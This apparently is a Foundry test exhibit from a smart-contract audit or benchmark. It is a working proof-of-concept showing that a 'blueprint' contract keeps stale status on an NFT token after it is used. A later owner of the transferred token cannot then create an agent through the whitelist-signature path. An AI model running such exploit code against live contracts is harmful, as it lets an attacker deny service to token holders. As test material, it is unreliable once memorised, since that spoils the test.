// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_434_L03_r1 {
    mapping(uint256 => address) private _owners;

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(_owners[tokenId] == from, "not owner");
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) external view returns (address) {
        return _owners[tokenId];
    }
}

contract Exploit_434_L03_r1 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 projectId, string memory proposal, string memory serverURL)
        internal
        view
        returns (bytes memory sig, address signer)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
        signer = vm.addr(pk);
    }

    function _whitelistSigData(
        bytes32 projectId,
        string memory proposal,
        address worker,
        string memory serverURL,
        uint256 tokenId,
        bytes memory sig
    ) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            projectId,
            proposal,
            worker,
            serverURL,
            tokenId,
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_434_L03_r1 nft = new SimpleNFT_434_L03_r1();
        blueprint.setNFTContractAddress(address(nft));

        uint256 carolPk = 0xC401;
        uint256 bobPk = 0xB0B;
        address carol = vm.addr(carolPk);
        address bob = vm.addr(bobPk);
        address alice = address(0xA11CE1);
        address relayer = address(0xBEEF);

        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);

        nft.mint(carol, 456);
        nft.mint(alice, 123);

        // Before probe: Carol uses a fresh token through the whitelist-signature path.
        (bytes memory sigCarol,) = _sign(carolPk, bytes32(uint256(1)), "proposal-carol", "url-carol");
        bytes memory dataCarol =
            _whitelistSigData(bytes32(uint256(1)), "proposal-carol", dummyAddress, "url-carol", 456, sigCarol);

        vm.prank(relayer);
        bool okBefore = _probe("whitelistSigAgent", address(blueprint), dataCarol);
        assertTrue(okBefore, "before probe failed");

        // Attack: Alice consumes token 123, then transfers the NFT to Bob.
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal-alice", dummyAddress, "url-alice", 123);

        vm.prank(alice);
        nft.transferFrom(alice, bob, 123);

        // After probe: Bob owns token 123, but stale Pickup status blocks fresh whitelist-signature creation.
        (bytes memory sigBob,) = _sign(bobPk, bytes32(uint256(3)), "proposal-bob", "url-bob");
        bytes memory dataBob =
            _whitelistSigData(bytes32(uint256(3)), "proposal-bob", dummyAddress, "url-bob", 123, sigBob);

        vm.prank(relayer);
        bool okAfter = _probe("whitelistSigAgent", address(blueprint), dataBob);
        assertFalse(okAfter, "after probe should revert");
    }
}
